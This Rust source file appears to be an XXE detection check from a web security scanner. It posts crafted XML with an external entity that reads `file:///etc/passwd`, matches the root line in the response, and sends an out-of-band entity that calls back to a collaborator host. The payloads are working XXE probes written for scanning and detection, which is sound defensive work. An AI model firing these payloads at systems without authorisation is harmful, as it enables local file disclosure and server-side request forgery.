//! XML external entity (XXE) injection — in-band and out-of-band.
//!
//! An XML parser that resolves external entities can be made to read local files
//! or call out to attacker hosts. This check runs **once per target** (it `wants`
//! only the synthetic [`PointKind::Request`]) and POSTs a crafted XML document to
//! the seed path:
//!
//! * **In-band**: a `SYSTEM "file:///etc/passwd"` entity expanded into the
//!   document body; the finding fires (zero-FP, `Certain`) when the response
//!   discloses an `/etc/passwd` root line — the same oracle as `path_traversal`.
//! * **Out-of-band**: a `SYSTEM "<oast-url>"` entity; the check arms the OAST
//!   channel, sends the probe, and files **no** in-band finding — the driver's
//!   correlation pass confirms it on callback (so a parser that resolves the
//!   entity but discards the body is still caught).
//!
//! If the target does not accept/parse XML, neither oracle triggers and the check
//! stays silent. With no OAST channel the out-of-band probe is skipped.

use artemis_scanner::{
    ActiveCheck, ActiveCtx, Confidence, InsertionPoint, NewFinding, PointKind, RequestTemplate,
    Severity,
};
use async_trait::async_trait;
use bytes::Bytes;
use regex::Regex;
use std::sync::LazyLock;

use super::finding;

/// The `root` account line in `/etc/passwd` (`root:<any>:0:0:`), the proof that
/// the external `file://` entity was expanded into the response.
static PASSWD_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"root:[^:]*:0:0:").expect("passwd signature compiles"));

/// XML external entity (XXE) injection.
pub struct Xxe;

#[async_trait]
impl ActiveCheck for Xxe {
    fn id(&self) -> &'static str {
        "xxe"
    }

    fn severity(&self) -> Severity {
        Severity::High
    }

    fn description(&self) -> &'static str {
        "XML external entity (XXE) injection: an external entity reads local files or calls out"
    }

    fn wants(&self, point: &InsertionPoint) -> bool {
        // Act once per target, building our own XML request.
        point.kind == PointKind::Request
    }

    async fn run(&self, ctx: &ActiveCtx, point: &InsertionPoint) -> Vec<NewFinding> {
        // --- In-band: file:///etc/passwd via an external entity ----------
        let in_band = xml_doc(r#"<!ENTITY xxe SYSTEM "file:///etc/passwd">"#);
        if let Ok(resp) = ctx.send(self.xml_request(ctx, &in_band)).await {
            let body = String::from_utf8_lossy(&resp.raw);
            if PASSWD_RE.is_match(&body) {
                return vec![finding(
                    ctx,
                    point,
                    self.id(),
                    "XML external entity (XXE) injection",
                    self.severity(),
                    Confidence::Certain,
                    "The server parsed an XML document that declared an external entity pointing at \
                     `file:///etc/passwd` and expanded its contents into the response, so the XML \
                     parser resolves attacker-controlled external entities. This enables local file \
                     disclosure and server-side request forgery. Disable DOCTYPE / external-entity \
                     processing in the XML parser (set it to non-validating with external entities \
                     off)."
                        .to_string(),
                    "an XXE `file:///etc/passwd` entity disclosed an `/etc/passwd` root line"
                        .to_string(),
                )];
            }
        }

        // --- Out-of-band: SYSTEM entity → OAST callback -----------------
        if let Some(payload) = ctx.oast_arm(
            self.id(),
            self.severity(),
            "XML external entity (XXE) injection (out-of-band)",
            "The server parsed an XML document whose external entity pointed at an \
             attacker-controlled host and resolved it — confirmed by a collaborator callback \
             carrying the unique payload id. Even when the fetched content never surfaces in the \
             response, this proves the XML parser resolves external entities (XXE), enabling \
             server-side request forgery and out-of-band file exfiltration. Disable DOCTYPE / \
             external-entity processing in the XML parser.",
            point,
        ) {
            let oob = xml_doc(&format!(r#"<!ENTITY xxe SYSTEM "{}">"#, payload.http_url));
            let _ = ctx.send(self.xml_request(ctx, &oob)).await;
            // File nothing in-band: the driver confirms on callback.
        }

        Vec::new()
    }
}

impl Xxe {
    /// Build a byte-exact `POST <seed-path>` carrying `body` as `application/xml`.
    fn xml_request(&self, ctx: &ActiveCtx, body: &str) -> Bytes {
        let path = ctx
            .template()
            .target
            .split('?')
            .next()
            .unwrap_or("/")
            .to_string();
        let host = ctx
            .template()
            .headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case("host"))
            .map(|(_, v)| v.clone())
            .unwrap_or_else(|| format!("{}:{}", ctx.host, ctx.port));
        let headers = vec![
            ("Host".to_string(), host),
            ("Content-Type".to_string(), "application/xml".to_string()),
            ("Accept".to_string(), "*/*".to_string()),
        ];
        RequestTemplate::new("POST", path, headers, Bytes::from(body.to_owned())).render()
    }
}

/// Wrap an `<!ENTITY ...>` declaration in a minimal XML document that references
/// it, so a resolving parser expands the entity into the `<data>` element.
fn xml_doc(entity_decl: &str) -> String {
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
         <!DOCTYPE data [ {entity_decl} ]>\n\
         <data>&xxe;</data>"
    )
}
